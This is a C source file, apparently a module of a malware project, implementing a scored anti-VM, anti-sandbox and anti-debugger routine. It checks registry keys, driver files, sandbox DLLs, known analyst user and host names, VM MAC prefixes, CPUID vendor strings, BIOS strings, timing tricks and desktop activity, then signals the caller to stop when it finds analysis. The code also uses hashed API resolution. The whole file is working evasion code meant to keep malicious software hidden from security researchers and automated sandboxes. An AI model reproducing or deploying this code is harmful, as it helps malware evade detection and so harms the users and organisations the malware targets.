#include "zerin.h"
#include <stdio.h>
#include <string.h>
#include <tlhelp32.h>
#include <iphlpapi.h>
#include <shlobj.h>
#if defined(__GNUC__) || defined(__clang__)
#include <cpuid.h>
#include <x86intrin.h>
#endif

// ============================================================================
// Anti-VM / Sandbox Detection — Score-Based System
//
// Tier 1 (10 pts): Definitive VM/sandbox artifacts
// Tier 2 (5 pts):  Strong indicators
// Tier 3 (2 pts):  Supplementary / environmental
// Threshold: 10 pts — any Tier 1 hit exits instantly
//
// Design: single process snapshot shared across all process-based checks,
// volatile timing to prevent optimizer removal, RDTSC for instrumentation
// detection, firmware string checks via registry.
// ============================================================================

#ifdef _WIN32

// --- Helpers ----------------------------------------------------------------

static int ci_cmp(const char *a, const char *b) {
    while (*a && *b) {
        char ca = (*a >= 'A' && *a <= 'Z') ? (*a + 32) : *a;
        char cb = (*b >= 'A' && *b <= 'Z') ? (*b + 32) : *b;
        if (ca != cb) return ca - cb;
        a++; b++;
    }
    return (unsigned char)*a - (unsigned char)*b;
}

static int ends_with_i(const char *str, const char *suffix) {
    size_t slen = strlen(str);
    size_t xlen = strlen(suffix);
    if (xlen > slen) return 0;
    return ci_cmp(str + slen - xlen, suffix) == 0;
}

// Case-insensitive substring search
static int contains_i(const char *haystack, const char *needle) {
    size_t hlen = strlen(haystack);
    size_t nlen = strlen(needle);
    if (nlen > hlen) return 0;
    for (size_t i = 0; i <= hlen - nlen; i++) {
        int match = 1;
        for (size_t j = 0; j < nlen; j++) {
            char a = haystack[i + j];
            char b = needle[j];
            if (a >= 'A' && a <= 'Z') a += 32;
            if (b >= 'A' && b <= 'Z') b += 32;
            if (a != b) { match = 0; break; }
        }
        if (match) return 1;
    }
    return 0;
}

// ============================================================================
// Unified process snapshot — taken once, used by analysis tools check,
// VM process check, and process count check. Avoids 3x CreateToolhelp32Snapshot.
// ============================================================================

typedef struct {
    int analysis_score;    // Tier 1: analysis tools running
    int vm_proc_score;     // Tier 2: VM guest processes
    int proc_count;        // Raw count for Tier 3
} proc_scan_result_t;

static proc_scan_result_t scan_processes(void) {
    proc_scan_result_t r = {0, 0, 0};

    // Tier 1: analysis / RE tools (10 pts, instant exit)
    static const char *analysis_tools[] = {
        "wireshark.exe", "fiddler.exe", "processhacker.exe",
        "procmon.exe", "procmon64.exe", "procexp.exe", "procexp64.exe",
        "x64dbg.exe", "x32dbg.exe", "ollydbg.exe",
        "ida.exe", "ida64.exe", "idaq.exe", "idaq64.exe",
        "windbg.exe", "dnspy.exe", "dnSpy.exe",
        "pestudio.exe", "die.exe", "autoruns.exe",
        "tcpview.exe", "dumpcap.exe", "httpdebuggerui.exe",
        "regmon.exe", "filemon.exe", "immunitydebugger.exe",
        "lordpe.exe", "petools.exe", "resourcehacker.exe",
        "fakenet.exe", "apimonitor-x64.exe", "apimonitor-x86.exe",
        NULL
    };

    // Tier 2: VM guest service processes (5 pts each)
    static const char *vm_procs[] = {
        "vmtoolsd.exe", "vmwaretray.exe", "vmwareuser.exe",
        "VBoxService.exe", "VBoxTray.exe",
        "qemu-ga.exe", "vdagent.exe", "vdservice.exe",
        "prl_tools.exe", "prl_cc.exe",
        "xenservice.exe",
        "SbieSvc.exe", "SbieCtrl.exe",
        NULL
    };

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return r;

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            r.proc_count++;

            // Check analysis tools (stop at first hit — 10 pts is threshold)
            if (r.analysis_score == 0) {
                for (int i = 0; analysis_tools[i]; i++) {
                    if (ci_cmp(pe.szExeFile, analysis_tools[i]) == 0) {
                        r.analysis_score = 10;
                        break;
                    }
                }
            }

            // Check VM processes (accumulate, may need 2 hits)
            if (r.vm_proc_score < 10) {
                for (int i = 0; vm_procs[i]; i++) {
                    if (ci_cmp(pe.szExeFile, vm_procs[i]) == 0) {
                        r.vm_proc_score += 5;
                        break;
                    }
                }
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return r;
}

// ============================================================================
// Tier 1: Definitive artifacts (10 pts each — instant exit)
// ============================================================================

static int check_vm_registry_keys(void) {
    static const char *keys[] = {
        "SOFTWARE\\VMware, Inc.\\VMware Tools",
        "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
        "SOFTWARE\\Microsoft\\Virtual Machine\\Guest\\Parameters",
        "SOFTWARE\\Parallels\\Parallels Tools",
        "SYSTEM\\CurrentControlSet\\Services\\VBoxGuest",
        "SYSTEM\\CurrentControlSet\\Services\\VBoxMouse",
        "SYSTEM\\CurrentControlSet\\Services\\VBoxSF",
        "SYSTEM\\CurrentControlSet\\Services\\vmci",
        "SYSTEM\\CurrentControlSet\\Services\\vmhgfs",
        "SYSTEM\\CurrentControlSet\\Services\\vmmemctl",
        "SYSTEM\\CurrentControlSet\\Services\\xenevtchn",
        "SYSTEM\\CurrentControlSet\\Services\\xennet",
        "SYSTEM\\CurrentControlSet\\Services\\xenvdb",
        NULL
    };

    HKEY hk;
    for (int i = 0; keys[i]; i++) {
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, keys[i], 0, KEY_READ, &hk) == ERROR_SUCCESS) {
            RegCloseKey(hk);
            return 10;
        }
    }
    return 0;
}

static int check_vm_driver_files(void) {
    static const char *drivers[] = {
        "VBoxMouse.sys", "VBoxGuest.sys", "VBoxSF.sys",
        "VBoxVideo.sys", "vboxdisp.dll", "vboxhook.dll",
        "vmci.sys", "vmhgfs.sys", "vmmemctl.sys",
        "vm3dmp.sys", "vmrawdsk.sys", "vmusbmouse.sys",
        "prl_fs.sys", "prl_tg.sys",
        NULL
    };

    char sys_dir[MAX_PATH];
    UINT len = GetSystemDirectoryA(sys_dir, MAX_PATH);
    if (len == 0 || len >= MAX_PATH - 40) return 0;

    char path[MAX_PATH];
    for (int i = 0; drivers[i]; i++) {
        snprintf(path, sizeof(path), "%s\\drivers\\%s", sys_dir, drivers[i]);
        if (GetFileAttributesA(path) != INVALID_FILE_ATTRIBUTES)
            return 10;

        if (ends_with_i(drivers[i], ".dll")) {
            snprintf(path, sizeof(path), "%s\\%s", sys_dir, drivers[i]);
            if (GetFileAttributesA(path) != INVALID_FILE_ATTRIBUTES)
                return 10;
        }
    }
    return 0;
}

static int check_sandbox_dlls(void) {
    // DLLs injected by sandbox/analysis frameworks into every process
    static const char *dlls[] = {
        "sbiedll.dll",      // Sandboxie
        "cuckoomon.dll",    // Cuckoo sandbox
        "api_log.dll",      // API monitor / some sandboxes
        "dir_watch.dll",    // Cuckoo/CAPE
        "pstorec.dll",      // SunBelt sandbox
        "vmcheck.dll",      // Virtual PC
        "wpespy.dll",       // WPE Pro (packet editor)
        "cmdvrt32.dll",     // Comodo sandbox
        "cmdvrt64.dll",     // Comodo sandbox
        "SxIn.dll",         // 360 Sandbox
        "Sf2.dll",          // Avast sandbox
        "snxhk.dll",        // Avast sandbox
        "avghooka.dll",     // AVG sandbox
        "avghookx.dll",     // AVG sandbox
        NULL
    };

    for (int i = 0; dlls[i]; i++) {
        if (GetModuleHandleA(dlls[i]) != NULL)
            return 10;
    }
    return 0;
}

static int check_sandbox_identity(void) {
    // Check both username and computer name
    static const char *bad_names[] = {
        "john", "malware", "sandbox", "virus", "test",
        "sample", "analyst", "cuckoo", "currentuser",
        "sand box", "maltest", "timmy", "emily",
        "peter wilson", "hong lee", "hapubws", "johndoe",
        "it admin", "willie", "joe sandbox", "miller",
        "malwaretest", "tequilaboomboom", "phil", "nmci",
        NULL
    };

    char buf[256];
    DWORD sz;

    // Username check
    sz = sizeof(buf);
    if (GetUserNameA(buf, &sz)) {
        for (int i = 0; bad_names[i]; i++) {
            if (ci_cmp(buf, bad_names[i]) == 0)
                return 10;
        }
    }

    // Computer name check
    sz = sizeof(buf);
    if (GetComputerNameA(buf, &sz)) {
        static const char *bad_hosts[] = {
            "sandbox", "cuckoo", "virus", "malware",
            "vmware", "virtualbox", "PC-PC", "SystemIT",
            "PC", "PC01", "PC02", "PC-PC",
            "DESKTOP-TROLOLO", "NfZtFbPfH", "ELICZ",
            "DESKTOP-QO5QU33", "DESKTOP-8K3CQGJ",
            NULL
        };
        for (int i = 0; bad_hosts[i]; i++) {
            if (ci_cmp(buf, bad_hosts[i]) == 0)
                return 10;
        }
    }

    return 0;
}

// ============================================================================
// Tier 2: Strong indicators (5 pts each)
// ============================================================================

static int check_vm_mac_prefix(void) {
    static const unsigned char vm_macs[][3] = {
        {0x00, 0x0C, 0x29}, // VMware
        {0x00, 0x50, 0x56}, // VMware
        {0x00, 0x05, 0x69}, // VMware
        {0x08, 0x00, 0x27}, // VirtualBox
        {0x52, 0x54, 0x00}, // QEMU/KVM
        {0x00, 0x1C, 0x42}, // Parallels
        {0x00, 0x16, 0x3E}, // Xen
        // NOTE: Hyper-V (00:15:5D) intentionally excluded — WSL2/Docker on real machines
    };

    ULONG buf_len = 0;
    GetAdaptersInfo(NULL, &buf_len);
    if (buf_len == 0) return 0;

    IP_ADAPTER_INFO *adapters = (IP_ADAPTER_INFO *)HeapAlloc(GetProcessHeap(), 0, buf_len);
    if (!adapters) return 0;

    int score = 0;
    if (GetAdaptersInfo(adapters, &buf_len) == NO_ERROR) {
        for (IP_ADAPTER_INFO *a = adapters; a; a = a->Next) {
            if (a->AddressLength < 3) continue;
            for (int i = 0; i < (int)(sizeof(vm_macs) / sizeof(vm_macs[0])); i++) {
                if (a->Address[0] == vm_macs[i][0] &&
                    a->Address[1] == vm_macs[i][1] &&
                    a->Address[2] == vm_macs[i][2]) {
                    score = 5;
                    goto mac_done;
                }
            }
        }
    }
mac_done:
    HeapFree(GetProcessHeap(), 0, adapters);
    return score;
}

static int check_cpuid_hypervisor(void) {
#if defined(__GNUC__) || defined(__clang__)
    unsigned int eax, ebx, ecx, edx;

    // Check hypervisor present bit (CPUID.1:ECX bit 31)
    if (!__get_cpuid(1, &eax, &ebx, &ecx, &edx))
        return 0;
    if (!(ecx & (1u << 31)))
        return 0; // No hypervisor — bare metal

    // Get hypervisor vendor string from leaf 0x40000000
    if (!__get_cpuid(0x40000000, &eax, &ebx, &ecx, &edx))
        return 0;

    char vendor[13];
    *(unsigned int *)(vendor + 0) = ebx;
    *(unsigned int *)(vendor + 4) = ecx;
    *(unsigned int *)(vendor + 8) = edx;
    vendor[12] = '\0';

    // Skip Microsoft Hv — WSL2 and Docker set this on real machines
    if (memcmp(vendor, "Microsoft Hv", 12) == 0)
        return 0;

    // Known VM hypervisor vendor strings (all exactly 12 bytes)
    // Use fixed byte arrays to avoid null-terminator issues with KVM's 9-char string
    static const char vm_vendors[][13] = {
        "VMwareVMware",     // VMware
        "VBoxVBoxVBox",     // VirtualBox
        {'K','V','M','K','V','M','K','V','M',0,0,0,0},  // KVM (9 chars + padding)
        "XenVMMXenVMM",     // Xen
        {'p','r','l',' ','h','y','p','e','r','v',' ',' ',0},  // Parallels
    };

    for (int i = 0; i < (int)(sizeof(vm_vendors) / sizeof(vm_vendors[0])); i++) {
        if (memcmp(vendor, vm_vendors[i], 12) == 0)
            return 5;
    }
#endif
    return 0;
}

static int check_debugger_attached(void) {
    typedef LONG (NTAPI *pNtQIP)(HANDLE, ULONG, PVOID, ULONG, PULONG);
    pNtQIP NtQIP = RESOLVE_API(HASH_NTDLL, HASH_NtQueryInformationProcess, pNtQIP);
    if (!NtQIP) {
        // Fallback if PEB walk failed
        return IsDebuggerPresent() ? 5 : 0;
    }

    // ProcessDebugPort = 7
    ULONG_PTR debug_port = 0;
    ULONG ret_len = 0;
    LONG status = NtQIP(GetCurrentProcess(), 7, &debug_port, sizeof(debug_port), &ret_len);
    if (status == 0 && debug_port != 0)
        return 5;

    // ProcessDebugObjectHandle = 0x1E — another debugger indicator
    HANDLE debug_obj = NULL;
    status = NtQIP(GetCurrentProcess(), 0x1E, &debug_obj, sizeof(debug_obj), &ret_len);
    if (status == 0 && debug_obj != NULL)
        return 5;

    if (IsDebuggerPresent())
        return 5;

    return 0;
}

static int check_sleep_acceleration(void) {
    // Use volatile to prevent the compiler from optimizing away the timing
    volatile ULONGLONG t1 = GetTickCount64();
    Sleep(300);
    volatile ULONGLONG t2 = GetTickCount64();

    // 300ms sleep completed in < 270ms → sandbox acceleration
    if ((t2 - t1) < 270)
        return 5;

    return 0;
}

static int check_firmware_strings(void) {
    // SMBIOS data in registry reveals VM vendor strings
    HKEY hk;
    char val[512];
    DWORD sz;

    static const char *vm_strings[] = {
        "vbox", "vmware", "qemu", "virtual", "bochs", "xen",
        "parallels", "innotek",
        NULL
    };

    // SystemBiosVersion
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
            "HARDWARE\\Description\\System",
            0, KEY_READ, &hk) == ERROR_SUCCESS) {

        sz = sizeof(val);
        if (RegQueryValueExA(hk, "SystemBiosVersion", NULL, NULL,
                (LPBYTE)val, &sz) == ERROR_SUCCESS) {
            val[sz < sizeof(val) ? sz : sizeof(val) - 1] = '\0';
            for (int i = 0; vm_strings[i]; i++) {
                if (contains_i(val, vm_strings[i])) {
                    RegCloseKey(hk);
                    return 5;
                }
            }
        }

        // VideoBiosVersion
        sz = sizeof(val);
        if (RegQueryValueExA(hk, "VideoBiosVersion", NULL, NULL,
                (LPBYTE)val, &sz) == ERROR_SUCCESS) {
            val[sz < sizeof(val) ? sz : sizeof(val) - 1] = '\0';
            for (int i = 0; vm_strings[i]; i++) {
                if (contains_i(val, vm_strings[i])) {
                    RegCloseKey(hk);
                    return 5;
                }
            }
        }
        RegCloseKey(hk);
    }

    // System manufacturer (BIOS)
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
            "HARDWARE\\Description\\System\\BIOS",
            0, KEY_READ, &hk) == ERROR_SUCCESS) {

        const char *value_names[] = {
            "SystemManufacturer", "SystemProductName",
            "BIOSVendor", NULL
        };
        for (int v = 0; value_names[v]; v++) {
            sz = sizeof(val);
            if (RegQueryValueExA(hk, value_names[v], NULL, NULL,
                    (LPBYTE)val, &sz) == ERROR_SUCCESS) {
                val[sz < sizeof(val) ? sz : sizeof(val) - 1] = '\0';
                for (int i = 0; vm_strings[i]; i++) {
                    if (contains_i(val, vm_strings[i])) {
                        RegCloseKey(hk);
                        return 5;
                    }
                }
            }
        }
        RegCloseKey(hk);
    }

    return 0;
}

static int check_rdtsc_timing(void) {
#if defined(__GNUC__) || defined(__clang__)
    // RDTSC measures actual CPU cycles — single-stepping or instrumentation
    // introduces massive overhead that's impossible to hide
    volatile unsigned long long t1 = __rdtsc();

    // Do a trivial operation that takes ~constant cycles on real hardware
    // but 100x+ under instrumentation
    volatile int dummy = 0;
    for (volatile int i = 0; i < 100; i++)
        dummy += i;
    (void)dummy;

    volatile unsigned long long t2 = __rdtsc();
    unsigned long long delta = t2 - t1;

    // On real hardware this loop takes ~500-2000 cycles
    // Under single-stepping/instrumentation: 100,000+ cycles
    if (delta > 50000)
        return 5;
#endif
    return 0;
}

// ============================================================================
// Tier 3: Supplementary / environmental (2 pts each)
// ============================================================================

static int check_cpu_cores(void) {
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    return (si.dwNumberOfProcessors <= 1) ? 2 : 0;
}

static int check_ram_size(void) {
    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    if (!GlobalMemoryStatusEx(&mem)) return 0;
    return (mem.ullTotalPhys < (2ULL * 1024 * 1024 * 1024)) ? 2 : 0;
}

static int check_disk_size(void) {
    ULARGE_INTEGER total;
    if (!GetDiskFreeSpaceExA("C:\\", NULL, &total, NULL)) return 0;
    return (total.QuadPart < (60ULL * 1024 * 1024 * 1024)) ? 2 : 0;
}

static int check_uptime(void) {
    return (GetTickCount64() < (10ULL * 60 * 1000)) ? 2 : 0;
}

static int check_recent_files(void) {
    char recent_path[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_RECENT, NULL, 0, recent_path) != S_OK)
        return 0;

    char search[MAX_PATH];
    snprintf(search, sizeof(search), "%s\\*.lnk", recent_path);

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(search, &fd);
    if (hFind == INVALID_HANDLE_VALUE)
        return 2;

    int count = 0;
    do { count++; } while (count < 4 && FindNextFileA(hFind, &fd));
    FindClose(hFind);
    return (count < 3) ? 2 : 0;
}

static int check_screen_resolution(void) {
    int cx = GetSystemMetrics(SM_CXSCREEN);
    int cy = GetSystemMetrics(SM_CYSCREEN);
    return (cx <= 800 && cy <= 600) ? 2 : 0;
}

static int check_installed_programs(void) {
    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA("C:\\Program Files\\*", &fd);
    if (hFind == INVALID_HANDLE_VALUE)
        return 2;

    int count = 0;
    do {
        if ((fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) &&
            fd.cFileName[0] != '.')
            count++;
    } while (FindNextFileA(hFind, &fd));
    FindClose(hFind);
    return (count < 8) ? 2 : 0;
}

static int check_mouse_movement(void) {
    // Sandboxes rarely simulate mouse activity
    POINT p1, p2;
    if (!GetCursorPos(&p1)) return 0;

    // Small sleep — the 300ms from sleep acceleration check already passed,
    // so we just recheck the position after a brief pause
    Sleep(50);

    if (!GetCursorPos(&p2)) return 0;

    // We can't conclude much from a single 50ms window, but combined with
    // checking if the cursor is stuck at 0,0 (default in many sandboxes)
    if (p1.x == 0 && p1.y == 0 && p2.x == 0 && p2.y == 0)
        return 2;

    return 0;
}

static int check_desktop_files(void) {
    // Real users have files on their desktop; fresh sandbox VMs don't
    char desktop[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_DESKTOPDIRECTORY, NULL, 0, desktop) != S_OK)
        return 0;

    char search[MAX_PATH];
    snprintf(search, sizeof(search), "%s\\*", desktop);

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(search, &fd);
    if (hFind == INVALID_HANDLE_VALUE)
        return 2;

    int count = 0;
    do {
        if (fd.cFileName[0] != '.') count++;
    } while (count < 4 && FindNextFileA(hFind, &fd));
    FindClose(hFind);
    return (count < 3) ? 2 : 0;
}

// ============================================================================
// Main entry point
// ============================================================================

int evasion_check_vm(void) {
    int score = 0;

    // ── Tier 1: Definitive artifacts (10 pts each) ──────────────────────

    score += check_vm_registry_keys();
    if (score >= 10) return 1;

    score += check_vm_driver_files();
    if (score >= 10) return 1;

    score += check_sandbox_dlls();
    if (score >= 10) return 1;

    score += check_sandbox_identity();
    if (score >= 10) return 1;

    // Single process snapshot — feeds analysis tools (T1), VM procs (T2), count (T3)
    proc_scan_result_t ps = scan_processes();
    score += ps.analysis_score;
    if (score >= 10) return 1;

    // ── Tier 2: Strong indicators (5 pts each) ──────────────────────────

    score += ps.vm_proc_score;
    if (score >= 10) return 1;

    score += check_vm_mac_prefix();
    if (score >= 10) return 1;

    score += check_cpuid_hypervisor();
    if (score >= 10) return 1;

    score += check_firmware_strings();
    if (score >= 10) return 1;

    score += check_debugger_attached();
    if (score >= 10) return 1;

    score += check_rdtsc_timing();
    if (score >= 10) return 1;

    score += check_sleep_acceleration();
    if (score >= 10) return 1;

    // ── Tier 3: Supplementary (2 pts each) ──────────────────────────────

    score += check_cpu_cores();
    if (score >= 10) return 1;

    score += check_ram_size();
    if (score >= 10) return 1;

    score += check_disk_size();
    if (score >= 10) return 1;

    score += check_uptime();
    if (score >= 10) return 1;

    // Use process count from the unified snapshot
    if (ps.proc_count < 25) score += 2;
    if (score >= 10) return 1;

    score += check_recent_files();
    if (score >= 10) return 1;

    score += check_screen_resolution();
    if (score >= 10) return 1;

    score += check_installed_programs();
    if (score >= 10) return 1;

    score += check_mouse_movement();
    if (score >= 10) return 1;

    score += check_desktop_files();
    if (score >= 10) return 1;

    return 0;
}

#else
// Non-Windows: no VM detection needed
int evasion_check_vm(void) { return 0; }
#endif
